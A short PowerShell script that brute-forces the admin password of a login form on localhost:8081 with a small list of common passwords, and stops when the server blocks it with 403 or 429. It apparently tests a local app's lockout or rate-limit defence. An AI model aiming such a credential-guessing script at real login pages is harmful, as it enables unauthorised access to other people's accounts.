Write-Host "Starting Brute Force Attack..." -ForegroundColor Red

$passwords = @("1111", "0000", "admin", "qwerty", "123", "password", "12345", "1234")
$url = "http://localhost:8081/login"

foreach ($p in $passwords) {
    Write-Host "Trying password: $p ..." -NoNewline
    
    try {
        $response = Invoke-WebRequest `
            -Uri $url `
            -Method POST `
            -Body "login=admin&password=$p" `
            -ContentType "application/x-www-form-urlencoded" `
            -UseBasicParsing

        if ($response.Content -like "*Welcome*") {
            Write-Host " SUCCESS!" -ForegroundColor Green
            Write-Host "`n*** FOUND PASSWORD: $p ***" -ForegroundColor Yellow -BackgroundColor Black
            break
        } else {
            Write-Host " Failed." -ForegroundColor DarkGray
        }
    } catch {
        $response = $_.Exception.Response
        if ($null -ne $response -and ($response.StatusCode -eq [System.Net.HttpStatusCode]::Forbidden -or $response.StatusCode -eq [System.Net.HttpStatusCode]::TooManyRequests)) {
            Write-Host " BLOCKED!" -ForegroundColor Red
            Write-Host "`n[!] Server blocked further requests! Status: $($response.StatusCode)" -ForegroundColor Red
            break
        } else {
            Write-Host " Error: $($_.Exception.Message)" -ForegroundColor Red
        }
    }
}
Write-Host "Attack finished." -ForegroundColor Yellow
